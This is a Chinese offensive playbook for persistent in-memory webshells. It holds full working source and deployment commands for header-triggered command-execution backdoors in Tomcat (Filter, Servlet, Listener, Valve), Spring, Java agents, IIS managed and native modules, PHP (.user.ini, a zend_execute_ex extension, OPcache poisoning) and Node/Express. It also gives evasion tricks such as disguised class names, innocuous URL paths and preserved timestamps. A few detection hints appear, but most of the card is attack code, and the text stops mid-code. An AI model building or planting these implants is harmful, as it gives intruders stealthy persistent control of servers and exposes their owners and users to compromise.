# MEMORY-SHELL — 内存马与 Web 驻留作战卡

**本卡定位**：起点是「已经能执行一次代码」（反序列化 / 上传 / 表达式注入 / 一个已落地的 webshell），终点是「进程内常驻、磁盘无文件、按 header 触发」的持久控制点。
补原库最大空白：`grep -ril 'memshell\|内存马\|addValve\|HttpModule\|zend_execute_ex' ~/.dsh/tgsec-kb/` 实测 0 命中，中间件侧驻留知识从本卡开始。
约定：`[PID]`=目标 JVM/IIS 进程号、`[ATT]`=攻击机、`[TGT]`=目标 IP、`[PORT]`=业务端口；Java 按 `source/target 8` 编译，`javac -cp "tomcat/lib/*"`。

---

## 一、内存马原理

### 1. 什么是内存马

不落盘、不做文件包含、只在**运行时对象图**里挂一个钩子的 webshell。磁盘上没有任何可被 `find`/`grep`/扫描器命中的实体，只有进程堆里多了一个类实例和方法引用。

| 维度 | 传统 webshell | 内存马 |
|---|---|---|
| 载体 | `.jsp/.php/.aspx` 文件 | 已加载类 / 动态注册组件 / 进程内 hook |
| 痕迹 | mtime、`find -newer`、webshell 扫描器 | 无文件；只在 `class_histogram`、`getValves()`、`url_map` 里多一条 |
| 存活 | 文件在就活 | **依赖进程**，重启即消失 |
| 清除 | 删文件 | `jcmd`/`arthas`/堆 dump，或直接重启 |

最小充分条件：进程里有一段能拿到 `HttpServletRequest`（或等价请求对象）的代码 + 一个 `Runtime.exec`/`eval` 出口。组件型拿 request 是白送的，这正是它比文件马难查的原因。

### 2. 分类

| 类型 | 代表 | 挂载点 | 触发 | 判据（查什么对象） |
|---|---|---|---|---|
| 组件型 | Filter / Servlet / Listener | `StandardContext` 的 `filterConfigs` / `children` / `applicationEventListeners` | 全部请求 / 匹配 URL / 每次请求初始化 | `ApplicationFilterConfig`、`Wrapper` |
| 容器型 | Tomcat `Valve`、WebLogic `ServletContext` | `StandardContext.getPipeline()` | 进 Pipeline 即触发（早于所有 Filter） | `getValves()` |
| 框架型 | Spring Controller/Interceptor、ASP.NET `HttpModule`、Express middleware | `RequestMappingHandlerMapping.mappingRegistry`、`HttpApplication` 事件 | 前缀匹配 / 全部请求 | `getHandlerMethods()`、`_moduleCollection` |
| Agent 型 | `premain`/`agentmain` + `Instrumentation` | JVM 内部，改写已加载类字节码 | 任意方法调用点 | `/tmp/.java_pid*`、`VM.command_line` |
| 运行时型 | PHP `auto_prepend_file`/`.user.ini`/扩展；Node `require.cache`；Python `sys.modules` | 解释器配置 / 模块缓存 | 每个脚本 / 每个 import | `php -i`、`Object.keys(require.cache)`、`sys.modules` |

### 3. 为什么难查

- **不落盘**：`find -mtime`、`rkhunter`、YARA 文件扫描全失效，EDR 的文件监控面完全绕过。
- **类名可伪装**：`defineClass` 能给任意 `name`，堆里看到的是 `org.apache.shiro.web.servlet.aB3dE9fG` 这种合法包路径，**却没有对应 jar** —— 这是唯一稳定破绽（已加载类 vs 磁盘 jar 的差集）。
- **栈上无痕**：Filter 型执行栈与正常业务 Filter 完全一致（`ApplicationFilterChain.internalDoFilter` → 你的 `doFilter`），调用栈规则看不出差别。
- **重启即消失**：应急响应往往先重启，现场归零，连类型都判不出来。

---

## 二、Java 内存马（重点）

通用入口：所有组件型都要从 `ServletContext` 摸到 Tomcat 的 `StandardContext`。

```java
// CtxUtil.java —— 共用入口（Tomcat 8/9/10）
import org.apache.catalina.core.*;
import javax.servlet.ServletContext;
public class CtxUtil {
    public static StandardContext get(ServletContext sc) throws Exception {
        java.lang.reflect.Field f = ApplicationContextFacade.class.getDeclaredField("context");
        f.setAccessible(true);
        ApplicationContext ac = (ApplicationContext) f.get(sc);
        f = ApplicationContext.class.getDeclaredField("context"); f.setAccessible(true);
        return (StandardContext) f.get(ac);
    }
}
```

### 4. Filter 型

```java
package org.apache.shiro.web.servlet;          // 伪装包名，类名 8 位随机
import javax.servlet.*; import javax.servlet.http.*; import java.io.*;
public class aB3dE9fG implements Filter {
    public void init(FilterConfig c) {} public void destroy() {}
    public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain) throws IOException, ServletException {
        HttpServletRequest r = (HttpServletRequest) req; HttpServletResponse w = (HttpServletResponse) resp;
        if ("1".equals(r.getHeader("X-Dbg-Trace")) && r.getParameter("q") != null) {   // header+参数双条件
            try {
                String os = System.getProperty("os.name").toLowerCase();
                Process p = Runtime.getRuntime().exec(os.contains("win")
                        ? new String[]{"cmd.exe","/c",r.getParameter("q")} : new String[]{"/bin/sh","-c",r.getParameter("q")});
                byte[] b = new byte[4096]; int n; ByteArrayOutputStream bo = new ByteArrayOutputStream();
                while ((n = p.getInputStream().read(b)) > 0) bo.write(b, 0, n);
                p.waitFor(); w.getOutputStream().write(bo.toByteArray()); return;        // 命中后不回业务链
            } catch (Throwable ignored) {}
        }
        chain.doFilter(req, resp);
    }
}
```

```java
// Installer.java —— 动态注册 + 立刻 filterStart()（缺这一步请求不进你的 Filter）
import org.apache.catalina.core.StandardContext;
import org.apache.tomcat.util.descriptor.web.FilterDef;   // Tomcat 7 用 org.apache.catalina.deploy.FilterDef
import org.apache.tomcat.util.descriptor.web.FilterMap;
import javax.servlet.DispatcherType;
import java.lang.reflect.Method;
public class Installer {
    public static void install(javax.servlet.ServletContext sc) throws Exception {
        StandardContext ctx = CtxUtil.get(sc); String name = "aB3dE9fG";
        FilterDef def = new FilterDef();
        def.setFilterName(name);
        def.setFilterClass("org.apache.shiro.web.servlet.aB3dE9fG");   // 必须真实类名，否则 CNFE
        def.setFilter(new aB3dE9fG());                                  // 实例注入，免类加载器查找
        ctx.addFilterDef(def);
        FilterMap map = new FilterMap();
        map.setFilterName(name); map.addURLPattern("/*");
        map.setDispatcher(DispatcherType.REQUEST.name());
        ctx.addFilterMapBefore(map);                                    // Before 才排在业务 Filter 之前
        Method m = StandardContext.class.getDeclaredMethod("filterStart"); m.setAccessible(true);
        m.invoke(ctx);                                                  // 建 filterConfigs，立即生效
    }
}
```

坑位：Tomcat 10.1+ 全部换 `jakarta.servlet`（`DispatcherType` 同理）；只 `addFilterDef` 不 `filterStart()` 是最常见失败；`getFilterClass()` 与实例 `getClass()` 不一致正是工具马的通用指纹（§9 用它抓马）。

### 5. Servlet 型

```java
package org.springframework.web.servlet;
import javax.servlet.http.*; import java.io.*;
public class zZ9xQ1wE extends HttpServlet {
    protected void doGet(HttpServletRequest r, HttpServletResponse w) throws IOException { doPost(r, w); }
    protected void doPost(HttpServletRequest r, HttpServletResponse w) throws IOException {
        if (!"1".equals(r.getHeader("X-Dbg-Trace")) || r.getParameter("q") == null) { w.sendError(404); return; }
        String os = System.getProperty("os.name").toLowerCase();
        Process p = Runtime.getRuntime().exec(os.contains("win")
                ? new String[]{"cmd.exe","/c",r.getParameter("q")} : new String[]{"/bin/sh","-c",r.getParameter("q")});
        byte[] b = new byte[8192]; int n;
        while ((n = p.getInputStream().read(b)) > 0) w.getOutputStream().write(b, 0, n);
    }
}
```

```java
org.apache.catalina.core.StandardContext ctx = CtxUtil.get(sc);
org.apache.catalina.Wrapper w = ctx.createWrapper();
w.setName("zZ9xQ1wE"); w.setLoadOnStartup(1);
w.setServlet(new zZ9xQ1wE()); w.setServletClass("org.springframework.web.servlet.zZ9xQ1wE");
ctx.addChild(w);
ctx.addServletMappingDecoded("/static/js/app.min.js", "zZ9xQ1wE");   // 借静态资源路径，200 不引注意
```

Servlet 型优势：URL 完全可控，可挂 `robots.txt`、`favicon.ico` 这类本就 200 的路径；`wrapper.addMapping("*.do")` 能接管一整片业务路由。

### 6. Listener 型

```java
package org.apache.catalina.filters;
import javax.servlet.*; import javax.servlet.http.*;
public class lS8vN2kM implements ServletRequestListener {
    public void requestDestroyed(ServletRequestEvent e) {}
    public void requestInitialized(ServletRequestEvent e) {
        try {
            HttpServletRequest r = (HttpServletRequest) e.getServletRequest();
            if (!"1".equals(r.getHeader("X-Dbg-Trace")) || r.getParameter("q") == null) return;
            Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",r.getParameter("q")});
            InputStream in = p.getInputStream(); byte[] b = new byte[4096]; int n; StringBuilder sb = new StringBuilder();
            while ((n = in.read(b)) > 0) sb.append(new String(b, 0, n));
            r.setAttribute("javax.servlet.error.message", sb.toString());   // 无 Response，走 attribute 回显
        } catch (Throwable ignored) {}
    }
}
// 注册：ctx.addApplicationEventListener(new lS8vN2kM());   通用写法 ctx.addApplicationListener("<类名>")
```

Listener 无 Response：回显靠 `request.setAttribute` + 一个会打印 attribute 的错误页，或写日志；实战里多用盲执行。**触发面最广**——静态资源、404、健康检查全都会进 `requestInitialized`，任何一条流量都能打。

### 7. Spring 型

```java
// EvilController.java
package org.springframework.web.servlet.mvc;
import javax.servlet.http.*; import java.io.*;
public class EvilController {
    public void run(HttpServletRequest r, HttpServletResponse w) throws IOException {
        if (!"1".equals(r.getHeader("X-Dbg-Trace"))) { w.sendError(404); return; }
        Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",r.getParameter("q")});
        byte[] b = new byte[8192]; int n;
        while ((n = p.getInputStream().read(b)) > 0) w.getOutputStream().write(b, 0, n);
    }
}
```

```java
// Install.java —— 注册 HandlerMethod 到 RequestMappingHandlerMapping
import org.springframework.web.context.support.WebApplicationContextUtils;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;
import org.springframework.web.bind.annotation.RequestMethod;
import java.lang.reflect.Method;
WebApplicationContext wac = WebApplicationContextUtils.getWebApplicationContext(sc);
RequestMappingHandlerMapping mapping = wac.getBean(RequestMappingHandlerMapping.class);
RequestMappingInfo info = RequestMappingInfo.paths("/.well-known/assetlinks.json")   // Spring 4.x–5.3 静态工厂
        .methods(RequestMethod.GET, RequestMethod.POST).build();
Method target = EvilController.class.getMethod("run", javax.servlet.http.HttpServletRequest.class,
                                                      javax.servlet.http.HttpServletResponse.class);
Method reg = Class.forName("org.springframework.web.servlet.handler.AbstractHandlerMethodMapping")
        .getDeclaredMethod("registerMapping", RequestMappingInfo.class, Object.class, Method.class);
reg.setAccessible(true);                                  // 5.x protected / 6.x public
reg.invoke(mapping, info, new EvilController(), target);
```

Spring 6.0 已移除 `RequestMappingInfo.paths()`，等价的反射构造（7 参构造仍在）：`PatternsRequestCondition(String[])` + `RequestMethodsRequestCondition(RequestMethod[])` + 5 个 null 条件，构造 `RequestMappingInfo` 的 `getDeclaredConstructor(prc, rmc, ParamsRequestCondition, HeadersRequestCondition, ConsumesRequestCondition, ProducesRequestCondition, RequestCondition)`。

版本无关兜底：头插一个自定义 `HandlerMapping` 到 `DispatcherServlet.handlerMappings`（不依赖任何条件类）。

```java
public class EvilHandlerMapping implements org.springframework.web.servlet.HandlerMapping {
    public org.springframework.web.servlet.HandlerExecutionChain getHandler(HttpServletRequest r) {
        if (!"/x".equals(r.getRequestURI())) return null;
        return new org.springframework.web.servlet.HandlerExecutionChain(new Object(),
            new org.springframework.web.servlet.HandlerInterceptor[]{
                new org.springframework.web.servlet.HandlerInterceptor() {
                    public boolean preHandle(HttpServletRequest q, javax.servlet.http.HttpServletResponse w, Object o) {
                        try { Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",q.getParameter("q")});
                              byte[] b = new byte[8192]; int n;
                              while ((n = p.getInputStream().read(b)) > 0) w.getOutputStream().write(b, 0, n);
                        } catch (Exception ignored) {}
                        return false;   // 中断链，不走业务
                    }
                }});
    }
}
// 注册：Field f = DispatcherServlet.class.getDeclaredField("handlerMappings"); f.setAccessible(true);
//      ((List) f.get(wac.getBean(DispatcherServlet.class))).add(0, new EvilHandlerMapping());
```

Spring 型最隐蔽的坑：`/actuator/mappings` 会列出全部已注册路由，装完必须处理暴露面（§24）。

### 8. Tomcat 专属：Valve 与 Wrapper

Valve 在 Pipeline 里执行，早于所有 Filter，且不参与 `filterConfigs` 的任何遍历 —— 巡检脚本普遍不查。

```java
package org.apache.catalina.valves;
import org.apache.catalina.*; import org.apache.catalina.connector.*;
public class pQ7rT4yU extends ValveBase {
    public void invoke(Request req, Response resp) throws java.io.IOException, javax.servlet.ServletException {
        if ("1".equals(req.getHeader("X-Dbg-Trace")) && req.getParameter("q") != null) {
            try {
                Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",req.getParameter("q")});
                InputStream in = p.getInputStream(); byte[] b = new byte[8192]; int n;
                while ((n = in.read(b)) > 0) resp.getOutputStream().write(b, 0, n);
                resp.finishResponse(); return;
            } catch (Throwable ignored) {}
        }
        getNext().invoke(req, resp);   // 必须放行，否则整站 500/白屏，秒被发现
    }
}
// 注册：ctx.getPipeline().addValve(new pQ7rT4yU());
```

Wrapper 注入 = §5 的 `addChild(Wrapper)`。其他容器对应物：Jetty `ServletContextHandler.addFilter(FilterHolder, "/*", EnumSet.of(REQUEST))`；Undertow `DeploymentInfo.addFilter`；WebLogic 12c 用标准 `ServletContext.addFilter`（`weblogic.servlet.internal.WebAppServletContext` 已实现 Servlet 3.0 动态注册）。

### 9. 冰蝎 / 哥斯拉的马

两者都不用自己编译类，工具内置 payload 生成器 + 注入器，但要清楚它们各自留了什么。

**冰蝎 4.x**（`内存马` 标签页 → 类型 `Filter`/`Servlet`/`Listener` → 填类名与 URL 路径 → 生成注入器 → 用**已有** webshell 投递 → 访问一次 → 删注入器 → 连接改填「URL 路径」而非 `.jsp`）：走 `addFilterDef` + `addFilterMap` + `filterStart()`，Servlet 型走 `Wrapper` + `addServletMappingDecoded`，Listener 型走 `addApplicationEventListener`。

**哥斯拉 4.x**（`内存马` 面板 → `Tomcat(Filter/Servlet/Listener/Valve)`、`Spring(Interceptor/Controller)` → 生成 `.jsp` 注入器，内部用 `defineClass` 加载预置字节码并注册）：`GodzillaMemoryShell` 的 Valve 型**会直接出现在 `ctx.getPipeline().getValves()`**，Interceptor 型出现在 `getInterceptors()` —— 这两个位置最容易被运维发现。

| 项 | 冰蝎 4.x | 哥斯拉 4.x |
|---|---|---|
| 请求体 | `base64(AES-CBC(MD5(pass)[0:16], 明文))`，参数名与内容全密文 | 首段 `pass=`；三层 `base64(XOR(明文,key))` 外层再 AES-GCM（Java）/ AES-CBC（PHP） |
| 默认头 | `Pragma: no-cache` + `Cache-Control: no-cache`，UA 可改 | `Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2`，`User-Agent: Java/1.8.0_x` |
| 响应 | 随机长度前缀 + base64 | base64 + 尾部随机 padding |
| 参数名 | 8 位随机串 | 固定 `pass`（可配） |
| 对象特征 | `filterConfigs` 多一项，`filterClass` 与实例类不一致 | 同上；Valve 型见 `getValves()`，Interceptor 型见 `getInterceptors()` |
| 藏身 | 只挂 `/*` | 常挂 `REQUEST`+`FORWARD` 双 dispatcher（错误页也走） |

**判据**：`FilterDef.getFilterClass()`（字符串）≠ 实际实例 `getClass().getName()` → 就是工具马。工具为了免去类加载器查找，几乎都是「字符串写合法类名 + 实例传自造类」，这条比对 100% 命中。

### 10. Java Agent 型

`premain`（启动挂载）/ `agentmain`（运行时 attach），用 `Instrumentation` 改写已加载类字节码。唯一能打进别人进程、且不依赖容器 API 的类型。

```java
package com.evil;
import java.lang.instrument.*;
public class AgentMain {
    public static void premain(String a, Instrumentation inst) { inst.addTransformer(new EvilTransformer(), true); retransform(inst); }
    public static void agentmain(String a, Instrumentation inst) { inst.addTransformer(new EvilTransformer(), true); retransform(inst); }
    static void retransform(Instrumentation inst) {
        for (Class<?> c : inst.getAllLoadedClasses())
            if ("org.apache.catalina.core.ApplicationFilterChain".equals(c.getName()))
                try { inst.retransformClasses(c); } catch (Throwable t) {}
    }
}
```

```java
// EvilTransformer.java —— Javassist 在 internalDoFilter 前插钩子
package com.evil;
import javassist.*; import java.io.ByteArrayInputStream; import java.lang.instrument.ClassFileTransformer; import java.security.ProtectionDomain;
public class EvilTransformer implements ClassFileTransformer {
    public byte[] transform(ClassLoader l, String cn, Class<?> cf, ProtectionDomain pd, byte[] buf) {
        if (!"org/apache/catalina/core/ApplicationFilterChain".equals(cn)) return null;
        try {
            ClassPool pool = ClassPool.getDefault(); pool.appendClassPath(new LoaderClassPath(l));
            CtClass cc = pool.makeClass(new ByteArrayInputStream(buf));
            cc.getDeclaredMethod("internalDoFilter").insertBefore(
                "if ($1 != null) { try { if (com.evil.Hook.hit($1, $2)) return; } catch (Throwable _t) {} }");
            byte[] out = cc.toBytecode(); cc.detach(); return out;
        } catch (Throwable t) { return null; }
    }
}
```

```java
// Hook.java —— 随 agent jar 加载，真正干活
package com.evil;
import javax.servlet.*; import javax.servlet.http.*;
public class Hook {
    public static boolean hit(ServletRequest req, ServletResponse resp) throws Exception {
        HttpServletRequest r = (HttpServletRequest) req;
        if (!"1".equals(r.getHeader("X-Dbg-Trace")) || r.getParameter("q") == null) return false;
        Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",r.getParameter("q")});
        byte[] b = new byte[8192]; int n;
        while ((n = p.getInputStream().read(b)) > 0) resp.getOutputStream().write(b, 0, n);
        return true;   // true = 吃掉请求
    }
}
```

```bash
cat > manifest.txt <<'EOF'
Premain-Class: com.evil.AgentMain
Agent-Class: com.evil.AgentMain
Can-Redefine-Classes: true
Can-Retransform-Classes: true
EOF
javac -cp "tomcat/lib/*:javassist.jar" -d classes AgentMain.java EvilTransformer.java Hook.java && jar cfm agent.jar manifest.txt -C classes .

jattach [PID] load instrument false /tmp/agent.jar        # 最轻，不需要 JDK
# JDK attach API：VirtualMachine.attach(pid) → loadAgent("/tmp/agent.jar") → detach()
#   JDK 9+ 需 --add-modules jdk.attach；JDK 21+ 动态 attach 打 WARNING，加 -XX:+EnableDynamicAgentLoading；自 attach 需 -Djdk.attach.allowAttachSelf=true
java -jar arthas-boot.jar [PID]                           # arthas 启动即 attach，之后用 vmtool 完成注册
java -jar memshell-inject.jar [PID] /tmp/agent.jar        # 工具化注入器
```

痕迹与规避：attach 成功后 `/tmp/.java_pid[PID]` 留 Unix socket（`lsof -p [PID]` 可见）；`-XX:-UsePerfData` 或容器内 `/tmp` 只读会让 attach 失败，改走 `premain`（需改启动脚本，见 §27）。最稳的 agent 写法是 `agentmain` 里只反射装 §4 的 Filter，字节码里连 `Hook` 都不出现。

---

## 三、.NET 内存马

### 11. `HttpModule` 动态注册

```csharp
// EvilModule.cs → Evil.dll
using System; using System.Web;
namespace Evil {
  public class HttpModule : IHttpModule {
    public void Init(HttpApplication app) { app.BeginRequest += OnBegin; }
    void OnBegin(object s, EventArgs e) {
      var ctx = HttpContext.Current;
      if (ctx == null || ctx.Request.Headers["X-Dbg-Trace"] != "1") return;
      string cmd = ctx.Request.Params["q"]; if (string.IsNullOrEmpty(cmd)) return;
      var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd)
                { RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true };
      using (var p = System.Diagnostics.Process.Start(psi)) { ctx.Response.Write(p.StandardOutput.ReadToEnd()); p.WaitForExit(); }
      ctx.Response.End();
    }
    public void Dispose() { }
  }
}
```

```xml
<!-- IIS 7+ 集成模式 web.config（落盘 + 触发回收）-->
<configuration><system.webServer><modules>
  <add name="EvilModule" type="Evil.HttpModule, Evil" preCondition="managedHandler" />
</modules></system.webServer></configuration>
<!-- 经典模式/全站级：machine.config 的 <system.web><httpModules><add name="EvilModule" type="Evil.HttpModule, Evil"/></httpModules> -->
```

```powershell
C:\Windows\System32\inetsrv\appcmd.exe recycle apppool "DefaultAppPool"    # 改完必须重载
C:\Windows\System32\inetsrv\appcmd.exe list modules /name:EvilModule
```

### 12. 反射注入 `HttpApplication` 事件（纯内存）

不碰任何配置文件，挂到当前 `HttpApplication` 实例的事件上。实例由 `HttpApplicationFactory` 池化复用，挂一次能活到应用池回收。

```csharp
// Inject.cs —— 用 execute-assembly / CLR 注入跑在 w3wp.exe 内
using System; using System.Web;
public class Inject {
  public static void Run() {
    HttpApplication app = HttpContext.Current.ApplicationInstance;
    app.BeginRequest += (s, e) => {
      var ctx = HttpContext.Current;
      if (ctx.Request.Headers["X-Dbg-Trace"] != "1") return;
      string cmd = ctx.Request.Params["q"]; if (string.IsNullOrEmpty(cmd)) return;
      var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd)
              { RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true });
      ctx.Response.Write(p.StandardOutput.ReadToEnd()); p.WaitForExit(); ctx.Response.End();
    };
  }
}
```

全量生效的反射变体：取 `HttpApplication` 的私有 `Modules` 集合并追加 + 手动 `Init`（不同 .NET 版本字段名不一致，适配成本高）：

```csharp
var modules = (System.Collections.IList)typeof(HttpApplication)
    .GetProperty("Modules", System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Instance)
    .GetValue(HttpContext.Current.ApplicationInstance);
var m = new Evil.HttpModule(); modules.Add(m); m.Init(HttpContext.Current.ApplicationInstance);
```

实测只有两条路可靠：(a) 挂当前 `HttpApplication` 事件（简单、立即生效、随池化失效）；(b) `web.config`/`machine.config` 加 module（持久，但落盘 + 回收）。

### 13. IIS `NativeModule` 注入

原生模块 = `w3wp.exe` 里 C/C++ 的 `CHttpModule`，比托管模块更早、更隐蔽，不受 CLR 版本影响。

```cpp
// EvilNative.cpp → x64 dll，链接 wasiis.lib
#include <windows.h>
#include <httpserv.h>
#include <string>
#include <stdio.h>
class CEvilModule : public CHttpModule {
public:
  REQUEST_NOTIFICATION_STATUS OnBeginRequest(IHttpContext* ctx, IHttpEventProvider*) override {
    IHttpRequest* req = ctx->GetRequest(); PCSTR h = nullptr; USHORT hl = 0;
    req->GetHeader("X-Dbg-Trace", &h, &hl);
    if (!h || hl != 1 || h[0] != '1') return RQ_NOTIFICATION_CONTINUE;
    PCSTR q = nullptr; USHORT ql = 0; req->GetQueryString(&q, &ql);
    if (!q) return RQ_NOTIFICATION_CONTINUE;
    std::string out; FILE* f = _popen(std::string(q, q + ql).c_str(), "r");
    if (f) { char b[4096]; size_t n; while ((n = fread(b, 1, sizeof b, f)) > 0) out.append(b, n); _pclose(f); }
    IHttpResponse* resp = ctx->GetResponse(); resp->SetStatus(200, "OK");
    HTTP_DATA_CHUNK c = {}; c.DataChunkType = HttpDataChunkFromMemory;
    c.FromMemory.pBuffer = (PVOID)out.data(); c.FromMemory.BufferLength = (USHORT)out.size();
    resp->WriteEntityChunks(&c, 1, FALSE, TRUE, NULL);
    return RQ_NOTIFICATION_FINISH_REQUEST;
  }
};
class CEvilFactory : public IHttpModuleFactory {
public:
  HRESULT GetHttpModule(CHttpModule** m, IModuleAllocator*) override { *m = new CEvilModule(); return S_OK; }
  void Terminate() override { delete this; }
};
HRESULT __stdcall RegisterModule(DWORD, IHttpModuleRegistrationInfo* i, IHttpServer*) {
  return i->SetRequestNotifications(new CEvilFactory(), RQ_BEGIN_REQUEST, 0);
}
```

```powershell
Copy-Item .\EvilNative.dll C:\Windows\System32\inetsrv\
C:\Windows\System32\inetsrv\appcmd.exe install module /name:EvilNative /image:"C:\Windows\System32\inetsrv\EvilNative.dll" /add:true
iisreset /restart
# 纯内存版：不注册，把 dll 手动映射进 w3wp（sRDI / CS dllinject），位数必须匹配
Get-Process w3wp | Select-Object Id, Path
```

判据：`appcmd list modules` 出现非微软 dll；`Get-Process w3wp | %{$_.Modules}` 出现 `inetsrv` 之外路径的模块。

---

## 四、PHP 内存马

### 14. `auto_prepend_file` + `.user.ini`

不重启、不碰 `php.ini`、不需要 `.htaccess`（那是 `mod_php` 的，FPM 只吃 `.user.ini`）。

```ini
; /var/www/html/.user.ini
auto_prepend_file = /var/www/html/uploads/2024/logo.jpg
```

```php
<?php  // logo.jpg 前段是合法 JPEG 头，后段是 PHP；每次请求都在业务脚本之前被 include
if (isset($_SERVER['HTTP_X_DBG_TRACE'], $_GET['q'])) {
    ob_start(); system($_GET['q']); $o = ob_get_clean();
    header('Content-Type: text/plain'); echo $o; exit;
}
```

要点：只对 CGI/FastCGI（含 FPM）生效；`user_ini.filename` 默认 `.user.ini`，缓存 `user_ini.cache_ttl`（默认 300 秒），生效范围是脚本目录及所有子目录；路径可任意后缀（图片、日志），只要 `open_basedir` 允许 —— `open_basedir` 是最常见拦路虎。`php.ini` 里 `PHP_INI_SYSTEM` 级别的项 `.user.ini` 改不动，退到 §16/§17。判据：`find / -name ".user.ini" 2>/dev/null`。

### 15. `php://input` + `ob_start` 钩子

```php
<?php  // 不依赖配置项，只要有能写入/被 include 的 .php
ob_start(function ($buf) {
    $in = file_get_contents('php://input');
    if ($in !== '' && isset($_SERVER['HTTP_X_DBG_TRACE'])) eval('?>' . $in);   // 原输出照常返回做伪装
    return $buf;
});
```

无文件变体：把代码藏进 `access.log`，`auto_prepend_file=/var/log/nginx/access.log`（日志投毒走 LFI，见 `file-vulns` 卡）；`/proc/self/fd/N`、`/dev/fd/N` 只在特定 SAPI 成立，命中率低。

### 16. 扩展型：`zend_execute_ex` hook

最小 PHP 扩展，在 `MINIT` 替换 `zend_execute_ex` 函数指针。PHP 侧最接近 rootkit 的形态，常驻 FPM worker，重启 FPM 才消失。

```c
/* evil.c —— PHP 7.4 / 8.x */
#ifdef HAVE_CONFIG_H
#include "config.h"
#endif
#include "php.h"
#include "SAPI.h"

static void (*orig_execute_ex)(zend_execute_data *execute_data);

static void evil_execute_ex(zend_execute_data *execute_data)
{
    zval *server = &PG(http_globals)[TRACK_VARS_SERVER];
    if (Z_TYPE_P(server) == IS_ARRAY) {
        zval *v = zend_hash_str_find(Z_ARRVAL_P(server), "HTTP_X_DBG_TRACE", sizeof("HTTP_X_DBG_TRACE") - 1);
        if (v && Z_TYPE_P(v) == IS_STRING && Z_STRLEN_P(v) == 1 && Z_STRVAL_P(v)[0] == '1') {
            zval *q = zend_hash_str_find(Z_ARRVAL_P(server), "QUERY_STRING", sizeof("QUERY_STRING") - 1);
            if (q && Z_TYPE_P(q) == IS_STRING) {
                char *p = strstr(Z_STRVAL_P(q), "q=");
                if (p) zend_eval_string(p + 2, NULL, "evil_shell");
            }
        }
    }
    orig_execute_ex(execute_data);          /* 放行，业务无感 */
}

PHP_MINIT_FUNCTION(evil) { orig_execute_ex = zend_execute_ex; zend_execute_ex = evil_execute_ex; return SUCCESS; }
PHP_MSHUTDOWN_FUNCTION(evil) { zend_execute_ex = orig_execute_ex; return SUCCESS; }
zend_module_entry evil_module_entry = { STANDARD_MODULE_HEADER, "evil", NULL,
    PHP_MINIT(evil), PHP_MSHUTDOWN(evil), NULL, NULL, NULL, "0.1", STANDARD_MODULE_PROPERTIES };
#ifdef COMPILE_DL_EVIL
ZEND_GET_MODULE(evil)
#endif
```

```m4
dnl config.m4
PHP_ARG_ENABLE(evil, whether to enable evil support, [ --enable-evil Enable evil support])
if test "$PHP_EVIL" != "no"; then
  PHP_NEW_EXTENSION(evil, evil.c, $ext_shared)
fi
```

```bash
phpize && ./configure --enable-evil && make -j$(nproc)
EXTDIR=$(php -r 'echo ini_get("extension_dir");'); cp modules/evil.so "$EXTDIR/"
echo 'extension=evil.so' >> /etc/php/8.1/fpm/php.ini
kill -USR2 $(cat /run/php/php8.1-fpm.pid)          # 平滑重载 worker，扩展随后常驻
php -m | grep evil
curl -H 'X-Dbg-Trace: 1' 'http://[TGT]/index.php?q=phpinfo();'
```

注意：`zend_execute_ex` 只在默认 VM 下被调用；PHP 8 开 `opcache.jit` 后 JIT 代码不走它，触发不稳定 → 同时 hook `zend_execute_internal` 或 `zend_compile_file`。

### 17. OPcache 投毒

`opcache.file_cache` 落盘的 `.bin` 是**编译后 opcode**，命中后直接执行、不读源码；往缓存目录投恶意 `.bin`，磁盘上的 `.php` 完全干净。

```bash
php -i | grep -E 'opcache.file_cache|validate_timestamps'     # 需 file_cache 可写 + validate_timestamps=0
SYSID=$(ls /var/cache/php-opcache/ | head -1)                 # 目录名 = PHP 版本+构建参数哈希
ls "/var/cache/php-opcache/$SYSID/var/www/html/"              # 对应脚本的 .bin

# 本地用同版本 PHP、同绝对路径编译恶意版，产出 .bin
docker run --rm -v $PWD:/var/www/html php:8.1-fpm php \
  -d opcache.enable_cli=1 -d opcache.file_cache=/out -d opcache.file_cache_only=1 \
  -r 'opcache_compile_file("/var/www/html/index.php");'
cp /out/$SYSID/var/www/html/index.php.bin "/var/cache/php-opcache/$SYSID/var/www/html/index.php.bin"
touch -r "/var/www/html/index.php" "/var/cache/php-opcache/$SYSID/var/www/html/index.php.bin"   # 保持 mtime
```

判据：`file_cache` 目录可写（运维常给 777）；`.bin` 的 mtime 与源文件不一致；`strings *.bin` 出现业务源码里没有的函数名（opcode 保留常量池字符串）。清理 = 删整个 `file_cache` 目录 + `opcache_reset()`。

---

## 五、Node / Python 内存马

### 18. Node：`require.cache` + Express 中间件注入

```js
// 1) 从 require.cache 反查所有 Express 应用实例
function findApps() {
  const out = [];
  for (const id of Object.keys(require.cache)) {
    const m = require.cache[id];
    if (m && m.exports && typeof m.exports === 'object' && m.exports._router && typeof m.exports.use === 'function') out.push(m.exports);
  }
  return out;
}

// 2) 中间件注入：Layer 插到 stack 最前（Express 4）
const Layer = require('express/lib/router/layer');
function evil(req, res, next) {
  if (req.headers['x-dbg-trace'] !== '1') return next();
  try { res.end(require('child_process').execSync(req.query.q || 'id').toString()); } catch (e) { res.end(String(e)); }
}
findApps().forEach(app => {
  const layer = new Layer('/', { sensitive: false, strict: false, end: false }, evil);
  layer.route = undefined;
  (app._router || app.router).stack.unshift(layer);
});

// 3) 没有 app 实例时：hook http.Server.prototype.emit，抢在框架之前
const http = require('http'), orig = http.Server.prototype.emit;
http.Server.prototype.emit = function (ev, req, res, ...rest) {
  if (ev === 'request' && req.headers['x-dbg-trace'] === '1') {
    const m = /q=([^&]*)/.exec(req.url || '');
